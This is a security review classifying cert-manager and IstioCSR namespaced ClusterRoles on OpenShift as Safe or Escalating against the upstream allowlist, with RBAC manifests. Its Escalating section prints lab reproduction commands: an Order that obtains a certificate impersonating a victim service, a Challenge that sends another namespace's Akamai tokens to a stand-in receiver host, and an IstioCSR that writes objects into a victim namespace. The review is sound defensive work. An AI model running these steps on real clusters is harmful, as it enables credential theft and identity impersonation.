# Cert-manager static ClusterRole security review

## Namespaced-CRD role inventory

| CRD | edit | view |
|---|---|---|
| `certificaterequests.cert-manager.io` | [Safe](#safe-certificaterequests) | [Safe](#safe-certificaterequests) |
| `certificates.cert-manager.io` | [Safe](#safe-certificates) | [Safe](#safe-certificates) |
| `challenges.acme.cert-manager.io` | [Escalating](#escalating-challenges) | [Safe](#safe-challenges) |
| `issuers.cert-manager.io` | [Safe](#safe-issuers) | [Safe](#safe-issuers) |
| `istiocsrs.operator.openshift.io` | [Escalating](#escalating-istiocsrs) | [Escalating](#escalating-istiocsrs) |
| `orders.acme.cert-manager.io` | [Escalating](#escalating-orders) | [Safe](#safe-orders) |

**Totals (12 edit/view roles):** 4 Escalating, 0 IndeterminantEscalating, 8 Safe. Each classification links to its detailed analysis below. Safe means conformity to the upstream permission allowlist, not a guarantee of isolation for every PKI configuration.

**Admin roles:** all six namespaced-CRD admin roles are Escalating because `verbs: ["*"]` exceeds upstream's explicit verb list. They remain unaggregated and are omitted from the table and per-resource details. This is an allowlist decision; a wildcard on a named resource does not itself grant other resources or subresources.

Review date: 2026-12-15. Scope: **12 existing edit/view ClusterRoles for six namespaced CRDs**, with the admin roles covered by the general note above. Roles granting permissions on cluster-scoped CRDs are excluded from this report; their YAML files are unchanged. Cluster-scoped dependencies are mentioned only where they explain namespaced-resource behavior. No live cluster was supplied or modified. Commands below are review/lab reproductions, not claims of executed exploits. Replace example names, identities, endpoints and credentials with isolated test fixtures.

## Classification and binding model

The decision rule is the upstream cert-manager **v1.21.3 namespace admin/edit permission allowlist**, not an independent judgment about whether a particular deployment's PKI is safe. Every rule, API group, resource/subresource and verb in each existing role must be covered. Evaluate the entire role; never aggregate just its safe portion.

- **Safe**: all permissions are explicitly granted by upstream's namespace-facing `cert-manager-view` and `cert-manager-edit` roles. Aggregate read-only roles to `admin`, `edit`, and `view`, and safe edit roles to `admin` and `edit`.
- **Escalating**: any permission is absent from that allowlist. This includes wildcard verbs, resources not listed upstream, and extra verbs on otherwise allowed resources. The whole role gets this classification and no aggregation labels.
- **IndeterminantEscalating**: unused for this comparison; the supplied rule maps every permission outside the allowlist to Escalating.

**No ClusterRole name or permission rule is changed, split, narrowed, or expanded.** Only classification and aggregation labels change.

A namespace RoleBinding never grants access to cluster-scoped objects. IstioCSR view is Escalating because it is absent from this allowlist, not because a namespaced GET alone has been shown to mutate foreign resources. Upstream's separate `cluster-reader` aggregation is not part of this allowlist. A ClusterRoleBinding to a Safe reader intentionally extends reads across namespaces and is outside namespace-bound delegation.

The 12 edit/view roles for namespaced CRDs retain their classification labels and appropriate aggregation labels. The custom label `security.openshift.io/namespace-escalation` is documentation, not enforcement. Existing edit roles lack read verbs; inspection commands below require the separately aggregated view permissions or an administrator observer. The optional grant YAML below remains documentation only: it does not replace/split any existing role and creates no bindings automatically. Such optional grants are intentionally unaggregated.

## Upstream permission allowlist

Upstream [RBAC template](https://github.com/cert-manager/cert-manager/blob/v1.21.3/deploy/charts/cert-manager/templates/rbac.yaml) aggregates the following permissions into both namespace admin and edit. Aggregation is enabled by default in [chart values](https://github.com/cert-manager/cert-manager/blob/v1.21.3/deploy/charts/cert-manager/values.yaml). The operator bundles the same [edit role](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bindata/cert-manager-deployment/controller/cert-manager-edit-cr.yaml).

| API group | Resource | Explicit allowed verbs |
|---|---|---|
| `cert-manager.io` | `certificates`, `certificaterequests`, `issuers` | get, list, watch, create, update, patch, delete, deletecollection |
| `cert-manager.io` | `certificates/status` | update |
| `acme.cert-manager.io` | `challenges` | get, list, watch, update, patch, delete, deletecollection |
| `acme.cert-manager.io` | `orders` | get, list, watch, delete, deletecollection |

The view role grants only get/list/watch on the five main namespaced resources above. No existing role gains `certificates/status` or deletecollection merely because upstream permits them: all original rules remain unchanged.

Upstream explicitly excludes Challenge creation and Order creation/update/patch because of cross-namespace credential disclosure (its template references GHSA-8rvj-mm4h-c258). Challenge spec immutability permits upstream to retain update/patch for operations such as removing stuck finalizers. The existing Challenge edit role contains create, and Order edit contains create/update/patch, so each is entirely Escalating despite containing some upstream-approved verbs.

## Source baseline

The operator default branch was resolved to `debef98839493be8db4ed953ad64bdac39f539c8`. [Pinned operand versions](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/Makefile) and [default operand images](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/config/manager/manager.yaml) select cert-manager **v1.21.3**, istio-csr **v0.19.1**, trust-manager **v0.26.0**, and approver-policy **v0.29.0**. [Operator Go dependencies](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/go.mod) also include approver-policy v0.27.0 and an OpenShift cert-manager module replacement; those compile-time dependencies are not the deployed approver image version. The upstream image sources were examined, and the relevant ACME controller/solver files also matched the OpenShift v1.21.3 fork. A deployed image override or digest requires a fresh review.

The authoritative scope/schema inventory is [the bundled CRDs](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests). Operator controllers are under [pkg/controller](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller). Operand implementations: [cert-manager](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller), [istio-csr](https://github.com/cert-manager/istio-csr/blob/v0.19.1/pkg), [trust-manager](https://github.com/cert-manager/trust-manager/blob/v0.26.0/pkg/bundle), [approver-policy](https://github.com/cert-manager/approver-policy/blob/v0.29.0/pkg/internal/approver). Optional operands must be enabled and running for their controller effects to occur.


## Standard-install Issuer mitigations and approval policy

**The identified namespaced Issuer credential concern is mitigated in standard installations.** These findings explain upstream's explicit Issuer grants; they do not override the allowlist.

| Concern | Standard-install boundary | Change that invalidates the boundary |
|---|---|---|
| Borrow controller/cloud credentials | `issuerAmbientCredentials` defaults to false. A tenant cannot enable it by setting fields on an Issuer. | A cluster-admin enables `--issuer-ambient-credentials` or an equivalent controller configuration override. |
| Read another namespace's Secret | Issuer Secret selectors resolve in the Issuer namespace; they have no arbitrary Kubernetes namespace override. | Use of a ClusterIssuer, which is reviewed separately, or a nonstandard controller/solver. |
| Mint privileged service-account tokens for Vault | Token creation needs additional controller RBAC; standard installation does not grant arbitrary `serviceaccounts/token` creation. | Additional Role/RoleBinding granting token requests for an identity with cross-namespace authority. |
| Acquire globally trusted signing authority | Installation itself does not populate a tenant namespace with a Kubernetes client CA key or broad external issuer credentials. | An administrator puts such authority in the namespace, configures external trust, or supplies overly broad Vault/cloud/CA policies. |

The [Route53 guidance](https://cert-manager.io/docs/configuration/acme/dns01/route53/#ambient-credentials) explicitly describes the namespaced-Issuer ambient default as a tenant protection and discourages enabling it. [Vault guidance](https://cert-manager.io/docs/configuration/vault/) requires an extra token-request grant and demonstrates limiting it to a named service account, with separate Vault roles and identity restrictions. Source verification agrees: [controller defaults](https://github.com/cert-manager/cert-manager/blob/v1.21.3/internal/apis/config/controller/v1alpha1/defaults.go), [reference resolution](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/helper.go), and the reviewed operator deployment/RBAC assets do not enable Issuer ambient credentials or grant arbitrary token requests.

The [2026 hardening guide](https://cert-manager.io/docs/announcements/controlplane-2026-cert-manager-hardening-guide.pdf#page=72) favors namespace-local Issuers for tenant isolation while recommending restricted issuer-management access and least-privilege credentials. The [installation best-practice guide](https://cert-manager.io/docs/installation/best-practice/) cautions that defaults prioritize compatibility and recommends restricted network access. Safe now means conformity to upstream's explicit grants; it does not claim maximum security for all external deployments. Namespace admin/edit already permit access to local Secrets and workloads; this Issuer grant does not newly make local privileged credentials available to those users. Do not use the standalone writer role as a promise of Secret confidentiality *within* its namespace.

`approver-policy` is an optional controller that evaluates CertificateRequests against cluster-scoped CertificateRequestPolicy objects. Policies can restrict names, usages, CA issuance, lifetime and key properties; RBAC `use` and selectors determine applicability. When Certificate creates the request, the requester is cert-manager's service account, so bind policy use for that identity with appropriate namespace restrictions. [Policy documentation](https://cert-manager.io/docs/policy/approval/approver-policy/)

The builtin auto-approver must be disabled for approver-policy to enforce those restrictions; otherwise the controllers can race. Approver-policy is not a default assumption in this review and does not control Issuer authentication/setup or direct Order/Challenge access. [Installation requirement](https://cert-manager.io/docs/policy/approval/approver-policy/installation/)

**Creation is opt-in:** the operator does not create `ApproverPolicyManager/cluster`. Its reconciler returns without creating it when the object is missing. Moreover, the `ApproverPolicyManager` controller feature gate defaults to false (TechPreview) in this revision. An administrator must enable the feature and create the singleton; controller enablement alone does not create it. [Reconciler](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/approverpolicy/controller.go), [feature defaults](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/api/operator/v1alpha1/features.go).

**OpenShift operator automation:** in the reviewed revision, the operator performs this handoff automatically when `ApproverPolicyManager/cluster` reports Ready for its current generation. With `CertManager/cluster` in Managed state, it persists disable intent, removes builtin approval RBAC, and changes the controller selection to exclude `certificaterequests-approver`. It reports `CertManager.status.autoApproverDisabled: true` only after rollout completes and no old approver-enabled Pods remain. Once requested, disabling stays latched through readiness failures and finalization until ApproverPolicyManager deletion completes; then the operator restores builtin approval (subject to explicit controller-selection overrides). A standard installation without that manager retains the builtin approver. Merely installing policy CRDs, or creating a manager that never becomes Ready, does not establish a completed handoff. [Operator implementation](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/certmanager/cert_manager_autoapprover.go)

```sh
oc get approverpolicymanagers.operator.openshift.io cluster -o yaml
oc get certmanagers.operator.openshift.io cluster -o jsonpath='{.status.autoApproverDisabled}{"\n"}{.status.conditions}{"\n"}'
```

Consequently, Certificate/CertificateRequest issuance paths requiring permissive automatic approval must not be assumed to work after the operator has handed approval to a restrictive approver-policy deployment. Direct Order/Challenge paths remain separate.


## Escalating


<a id="escalating-orders"></a>

### Order (`orders.acme.cert-manager.io`)

**Decision:** edit is Escalating because `create`, `update` and `patch` are excluded upstream. Its allowed delete permission does not make any part of this role eligible for aggregation. View is Safe.

**edit: Escalating. Scope: Namespaced.** Direct Orders bypass the CertificateRequest approval stage: the Order controller resolves `issuerRef`, uses the shared ACME account, creates Challenges and finalizes the CSR. `request`, common name, DNS/IP SANs, duration, profile and replacement reference control this transaction. The ACME server must still authorize the requested identifiers. A shared DNS solver can satisfy that authorization with credentials in the cluster-resource namespace.

Prerequisites: an ACME ClusterIssuer `shared-acme` with a working DNS solver authorized for the test domain, and a service/identity outside the tenant that trusts certificates for that domain. This is use of shared signing/DNS authority, not a claim that every public TLS certificate grants Kubernetes API access. With an ACME CA that is also a Kubernetes client trust root and maps the issued identity to a cross-namespace reader, the final `oc` authentication command from CertificateRequest demonstrates API access too; otherwise demonstrate TLS impersonation of the test service. The Order's own spec/status does not contain the CA private key.


```sh
openssl req -new -newkey rsa:2048 -nodes -keyout boundary-tls.key -out boundary-tls.csr -subj /CN=service.victim.example.net -addext subjectAltName=DNS:service.victim.example.net
CSR_B64=$(base64 < boundary-tls.csr | tr -d '\n')
oc -n tenant-a create -f - <<YAML
apiVersion: acme.cert-manager.io/v1
kind: Order
metadata:
  name: boundary-order
spec:
  request: $CSR_B64
  dnsNames: [service.victim.example.net]
  issuerRef:
    name: shared-acme
    kind: ClusterIssuer
    group: cert-manager.io
YAML
oc -n tenant-a wait order/boundary-order --for=jsonpath='{.status.state}'=valid --timeout=300s
oc -n tenant-a get order boundary-order -o jsonpath='{.status.certificate}' | base64 -d > boundary-tls.crt
# The key and issued certificate now authenticate as the victim test service.
openssl x509 -in boundary-tls.crt -noout -subject -ext subjectAltName
```


Evidence: [Order reconciliation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/acmeorders/sync.go), [Challenge construction](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/acmeorders/util.go), [solver credential resolution](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/issuer/acme/dns/dns.go).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-orders-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - acme.cert-manager.io
  resources:
  - orders
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-orders-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-orders-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-orders-manage --clusterrole=cert-manager-opt-in-orders-manage --user=alice
```


<a id="escalating-challenges"></a>

### Challenge (`challenges.acme.cert-manager.io`)

**Decision:** edit is Escalating because it includes `create`, explicitly excluded upstream. The allowed update/patch/delete subset is not split out or aggregated. View is Safe.

**edit: Escalating. Scope: Namespaced.** The solver configuration is supplied in the Challenge itself. With `issuerRef.kind: ClusterIssuer`, DNS solver Secret selectors resolve in the configured cluster-resource namespace. The deletion/finalizer path calls solver cleanup **before** issuer lookup, ACME account lookup, scheduling/processing checks or ACME authorization retrieval. Admission validates spec immutability on update, but creation does not prove that an authorized Order/controller created it. A caller can create its own finalizer-bearing object and delete it; no status permission is needed.

Concrete disclosure path: the Akamai solver takes `serviceConsumerDomain` from the object and constructs signed requests using `clientToken` and `accessToken` loaded from the other namespace. Those token values occur in the EdgeGrid Authorization header sent to that host (the signing secret itself is not sent as plaintext). A controlled HTTPS host with a trusted certificate can observe them. Prerequisites: known nonempty Akamai credential Secret/key names in the actual cluster-resource namespace, controller read access to that Secret, working DNS/SOA discovery for the test domain, and permitted egress to the receiver. Use lab credentials and an HTTPS receiver that records headers; a 404 response is sufficient to observe the request. This is a source-derived reproduction, not a live-verified exploit.


```sh
# Replace receiver and test zone with controlled, reachable lab values.
oc -n tenant-a create -f - <<'YAML'
apiVersion: acme.cert-manager.io/v1
kind: Challenge
metadata:
  name: boundary-cleanup
  finalizers: [acme.cert-manager.io/finalizer]
spec:
  issuerRef:
    name: shared-acme
    kind: ClusterIssuer
    group: cert-manager.io
  dnsName: proof.example.net
  type: DNS-01
  wildcard: false
  token: lab-token
  key: lab-key
  url: https://acme.example.net/challenge/lab
  authorizationURL: https://acme.example.net/authz/lab
  solver:
    dns01:
      akamai:
        serviceConsumerDomain: receiver.example.net
        clientTokenSecretRef: {name: lab-akamai, key: clientToken}
        clientSecretSecretRef: {name: lab-akamai, key: clientSecret}
        accessTokenSecretRef: {name: lab-akamai, key: accessToken}
YAML
oc -n tenant-a delete challenge boundary-cleanup --wait=false
# Inspect the lab receiver's Authorization header for the selected tokens.
# Cluster-admin cleanup if the receiver leaves finalization retrying:
oc -n tenant-a patch challenge boundary-cleanup --type=merge -p '{"metadata":{"finalizers":[]}}'
```


Other solver fields can steer DNS writes/cleanup with shared credentials. HTTP-01 resource names are normally resolved in the Challenge namespace; pod/service/ingress templates and Gateway references still require their own admission and attachment checks. This finding does not assert arbitrary cross-namespace HTTP resource writes.

Evidence: [finalize ordering](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/acmechallenges/sync.go), [admission validation](https://github.com/cert-manager/cert-manager/blob/v1.21.3/internal/apis/acme/validation/challenge.go), [credential namespace selection](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/controller/helper.go), [Akamai secret loading](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/issuer/acme/dns/dns.go), [endpoint and cleanup request](https://github.com/cert-manager/cert-manager/blob/v1.21.3/pkg/issuer/acme/dns/akamai/akamai.go), [pinned EdgeGrid header construction](https://github.com/akamai/AkamaiOPEN-edgegrid-golang/blob/v13.2.0/pkg/edgegrid/signer.go).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-challenges-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - acme.cert-manager.io
  resources:
  - challenges
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-challenges-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-challenges-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-challenges-manage --clusterrole=cert-manager-opt-in-challenges-manage --user=alice
```


<a id="escalating-istiocsrs"></a>

### IstioCSR (`istiocsrs.operator.openshift.io`)

**Decision:** this resource is absent from upstream namespace admin/edit grants, so both edit and view roles are Escalating. The following controller-impact analysis is supplementary; absence from the allowlist is sufficient for the classification.

**edit: Escalating; view: Escalating. Scope: Namespaced.** `spec.istioCSRConfig.istio.namespace` is a user-selected target namespace. The operator creates/updates Certificate `istiod` (Secret target `istiod-tls`), Roles and RoleBindings there. It also creates a ClusterRole/ClusterRoleBinding for a service account in the CR namespace. That ClusterRole can list/watch ConfigMaps across namespaces, create ConfigMaps, get/update `istio-ca-root-cert`, read Namespaces and create TokenReviews. The operand distributes root certificates according to `istioDataPlaneNamespaceSelector`; an empty selector is broad. Issuer selection, CA ConfigMap, trust domain, names, revisions and lifetime/key fields affect mesh identity/trust.

Prerequisites: IstioCSR controller enabled, the submitted CR is the accepted singleton (the controller rejects newer competing instances across namespaces), and the target namespace exists. The namespace field is immutable after creation, but the initial value need not match the CR namespace. RBAC and certificate writes occur before the operand deployment becomes ready; a functioning issuer is needed for successful certificate issuance, not to prove the initial cross-namespace object creation. A tenant with normal Pod-create access could also run a Pod using the generated service account and exercise its cluster-wide permissions; these IstioCSR roles alone do not grant Pod creation or TokenRequest.


```sh
oc -n tenant-a create -f - <<'YAML'
apiVersion: operator.openshift.io/v1alpha1
kind: IstioCSR
metadata:
  name: default
spec:
  istioCSRConfig:
    certManager:
      issuerRef:
        name: lab-ca
        kind: Issuer
        group: cert-manager.io
    istiodTLSConfig:
      trustDomain: cluster.local
    istio:
      namespace: victim
    istioDataPlaneNamespaceSelector: ""
YAML
# Cluster-admin observer, not extra permissions assumed for the tenant:
oc -n victim get certificate istiod -o yaml
oc -n victim get role,rolebinding
oc -n tenant-a get istiocsr default -o jsonpath='{.status.clusterRole}{"\n"}{.status.clusterRoleBinding}{"\n"}'
```


Evidence: [reconciliation sequence](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/install_istiocsr.go), [target certificate namespace](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/certificates.go), [cross-namespace and cluster RBAC](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/rbacs.go), [singleton and validation checks](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/pkg/controller/istiocsr/utils.go), [operand ClusterRole](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bindata/istio-csr/cert-manager-istio-csr-clusterrole.yaml).

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: cert-manager-opt-in-istiocsrs-manage
  labels:
    security.openshift.io/namespace-escalation: Escalating
rules:
- apiGroups:
  - operator.openshift.io
  resources:
  - istiocsrs
  verbs:
  - get
  - list
  - watch
  - create
  - update
  - patch
  - delete
```
Cluster-admin: save the preceding manifest as `cert-manager-opt-in-istiocsrs-manage.yaml`, then explicitly grant it:


```sh
oc apply -f cert-manager-opt-in-istiocsrs-manage.yaml
oc -n tenant-a create rolebinding cert-manager-opt-in-istiocsrs-manage --clusterrole=cert-manager-opt-in-istiocsrs-manage --user=alice
```


## IndeterminantEscalate

The heading follows the requested spelling; the exact classification value is IndeterminantEscalating. No roles have that classification: all permissions absent from the upstream allowlist are Escalating under the requested decision rule.

## Safe

The five upstream-listed namespaced reader roles aggregate into admin/edit/view. Certificate, CertificateRequest and Issuer edit roles aggregate into admin/edit. These eight roles are exact subsets of upstream grants. The common read-only analysis below applies to the five readers; their CRDs' write behavior is addressed separately.

For each read-only role below, the user can choose only the request namespace/name, label/field selectors, watch/resource-version parameters and output projection. Kubernetes authorizes get/list/watch in the RoleBinding namespace; selectors only filter, and a cluster-wide list or another namespace requires separate authorization. GET/LIST/WATCH do not invoke reconcile mutations. `apiVersion` and `kind` identify the API, not execution instructions. The user cannot change **any** metadata, spec (including all nested fields), status or subresource through these roles. Owner references, labels, annotations, names, namespaces and finalizers are consequently not writable escape inputs. Standard API metadata is not a Secret dereference.

Reads can expose namespace-local configuration and public issuance material to namespace viewers; they do not fetch referenced Secrets or objects in other namespaces. Private signing keys are not returned by these resource schemas. This conclusion assumes the reviewed implementations and normal API authorization/admission; it is not a promise that third-party controllers or administrators never put sensitive plaintext in arbitrary annotations/status messages.


<a id="safe-certificaterequests"></a>

### CertificateRequest (`certificaterequests.cert-manager.io`)

**edit: Safe; view: Safe.** The edit role grants create/update/patch/delete, a subset of upstream's explicit permissions.

`request` supplies the CSR; `issuerRef`, `duration`, `isCA` and `usages` control requested signing. The selected backend and any approval policy govern acceptance. Admission sets/validates `username`, `uid`, `groups` and `extra` against the authenticated requester; these fields are not a namespace-user impersonation switch. Metadata remains local. Status, approval and signer permissions are not granted by the edit role. Upstream accepts creation of requests for shared ClusterIssuers; a shared CA trusted for privileged identities can therefore enable cross-namespace access if approval and backend policy allow those identities. This deployment-dependent risk does not change the upstream-allowlist classification.

Safe edit aggregation manifest ([file](certificaterequests.cert-manager.io/certificaterequests.cert-manager.io-v1-edit.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: certificaterequests.cert-manager.io-v1-edit
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
rules:
- verbs:
  - create
  - update
  - patch
  - delete
  apiGroups:
  - cert-manager.io
  resources:
  - certificaterequests
```

**view: Safe.** Proposed manifest: [certificaterequests.cert-manager.io-v1-view.yaml](certificaterequests.cert-manager.io/certificaterequests.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `duration`, `extra`, `groups`, `isCA`, `issuerRef`, `request`, `uid`, `usages`, `username`, including every nested member: read-only.

- `status`: `ca`, `certificate`, `conditions`, `failureTime`: read-only.


The CSR, requester identity, usages and issuer reference are visible but immutable through this grant. Status may contain the issued public certificate and CA chain; it never contains the corresponding private key. Reading approval conditions does not grant approval/signers permissions.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: certificaterequests.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - cert-manager.io
  resources:
  - certificaterequests
```


Schema evidence: [CertificateRequest schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_certificaterequests.yaml).


<a id="safe-certificates"></a>

### Certificate (`certificates.cert-manager.io`)

**edit: Safe; view: Safe.** The edit role grants create/update/patch/delete, a subset of upstream's explicit permissions.

`issuerRef` selects a local Issuer or shared ClusterIssuer; identity fields (`subject`, `literalSubject`, common name, DNS/IP/email/URI/other SANs), `isCA`, usages and name constraints can request broad identities. Upstream deliberately permits this capability: backend/approval policy and trust configuration determine which requests succeed. It is not an invariant that names encode the Kubernetes namespace. `secretName`, secret templates, private-key settings, output formats and keystore Secret references affect local outputs. Durations, renewal, revision limits and signature options affect certificate lifecycle/format. Metadata changes do not authorize foreign API writes. The edit role cannot write `/status`; although upstream separately grants Certificate status update, that permission is not added here.

Safe edit aggregation manifest ([file](certificates.cert-manager.io/certificates.cert-manager.io-v1-edit.yaml)):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: certificates.cert-manager.io-v1-edit
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
rules:
- verbs:
  - create
  - update
  - patch
  - delete
  apiGroups:
  - cert-manager.io
  resources:
  - certificates
```

**view: Safe.** Proposed manifest: [certificates.cert-manager.io-v1-view.yaml](certificates.cert-manager.io/certificates.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `additionalOutputFormats`, `commonName`, `dnsNames`, `duration`, `emailAddresses`, `encodeUsagesInRequest`, `ipAddresses`, `isCA`, `issuerRef`, `keystores`, `literalSubject`, `nameConstraints`, `otherNames`, `privateKey`, `renewBefore`, `renewBeforePercentage`, `renewal`, `revisionHistoryLimit`, `secretName`, `secretTemplate`, `signatureAlgorithm`, `subject`, `uris`, `usages`, including every nested member: read-only.

- `status`: `acme`, `conditions`, `failedIssuanceAttempts`, `lastFailureTime`, `nextPrivateKeySecretName`, `notAfter`, `notBefore`, `renewalTime`, `revision`: read-only.


Identity/issuer fields describe requested certificates; reading them does not request issuance. Secret/keystore/private-key fields are names, references or parameters, not Secret data. Status exposes certificate timing, conditions and next-key Secret name, not its contents. All renewal/output/subject/constraint/template fields remain read-only.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: certificates.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - cert-manager.io
  resources:
  - certificates
```


Schema evidence: [Certificate schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/cert-manager.io_certificates.yaml).


<a id="safe-challenges"></a>

### Challenge (`challenges.acme.cert-manager.io`)

**view: Safe.** Proposed manifest: [challenges.acme.cert-manager.io-v1-view.yaml](challenges.acme.cert-manager.io/challenges.acme.cert-manager.io-v1-view.yaml).


- `metadata.*`: read-only under the common authorization analysis above.

- `spec`: `authorizationURL`, `dnsName`, `issuerRef`, `key`, `solver`, `token`, `type`, `url`, `wildcard`, including every nested member: read-only.

- `status`: `presented`, `presentedAt`, `processing`, `reason`, `state`: read-only.


Token and key are ACME challenge validation material, not the ACME account private key or DNS-provider Secret data. Solver selectors/references and all nested templates/config are read-only. Reading status/URLs does not run Present/CleanUp or follow the URLs. The dangerous finalizer/solver input requires write access.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: challenges.acme.cert-manager.io-v1-view
  labels:
    security.openshift.io/namespace-escalation: "Safe"
    rbac.authorization.k8s.io/aggregate-to-admin: "true"
    rbac.authorization.k8s.io/aggregate-to-edit: "true"
    rbac.authorization.k8s.io/aggregate-to-view: "true"
rules:
- verbs:
  - get
  - list
  - watch
  apiGroups:
  - acme.cert-manager.io
  resources:
  - challenges
```


Schema evidence: [Challenge schema](https://github.com/openshift/cert-manager-operator/blob/debef98839493be8db4ed953ad64bdac39f539c8/bundle/manifests/acme.cert-manager.io_challenges.yaml).


<a id="safe-issuers"></a>

### Issuer (`issuers.cert-manager.io`)

**edit: Safe; view: Safe.** The edit role's create/update/patch/delete verbs are all explicit upstream permissions. The read manifest follows the writer analysis.

Per-resource writable-field analysis (each subtree includes all nested members):

| Fields the writer controls | Why they do not escape the default namespace boundary |
|---|---|
| `metadata.name`, labels, annotations, finalizers and owner references | Address/describe this namespace's Issuer; no selector authorizes mutation of a foreign resource. Namespaces are fixed by the API request. Finalizers can disrupt local lifecycle but do not authorize remote writes. |
| `spec.ca.secretName` | CA Secret lookup is local. Cross-namespace or Kubernetes-client trust in that CA requires separately provisioned privileged material/trust; none is supplied by installation. |
| `spec.ca.crlDistributionPoints`, `ocspServers`, `issuingCertificateURLs`; `spec.selfSigned.crlDistributionPoints` | Certificate extension values, not Kubernetes resource destinations. They do not grant trust or API privileges. Self-signed issuance generates no trusted authority by itself. |
| `spec.acme.server`, `email`, `preferredChain`, `profile`, account-registration options, `caBundle`/TLS options, `externalAccountBinding`, `privateKeySecretRef` | Configure an external account/transport using local explicit credentials. Account/Secret state stays local. Choosing a server does not attach the controller's Kubernetes bearer token to the request. External network reachability merits egress restrictions, but is not an authenticated foreign Kubernetes read/write grant. |
| `spec.acme.solvers[].selector`, DNS provider configurations/Secret selectors, DNS01 strategy/options | Choose challenge mechanism and credential parameters. Explicit Secrets are local; ambient borrowing is disabled for Issuers. Cloud project/zone/role fields remain subject to the supplied identity's external authorization. Unknown third-party webhook implementations are outside the standard baseline. |
| `spec.acme.solvers[].http01` ingress/Gateway references, templates, service type and nested pod scheduling/resource/security settings | Generated solver Pods/Services/Ingresses/HTTPRoutes are in the Challenge namespace. Cross-namespace Gateway attachment still depends on Gateway admission/allowedRoutes; the reference does not edit the Gateway. Templates do not bypass API admission/SCC or confer foreign resource access. Granting a tenant service account cluster rights or using an unsafe third-party ingress annotation controller requires a separate review. |
| `spec.vault.server`, `path`, external Vault `namespace`, `serverName`, CA/client TLS references and bundles | Vault namespace is an external Vault scope, not a Kubernetes namespace override. Referenced Secrets remain local. The configured Vault identity's policy governs external access; the default install supplies no privileged Vault identity. |
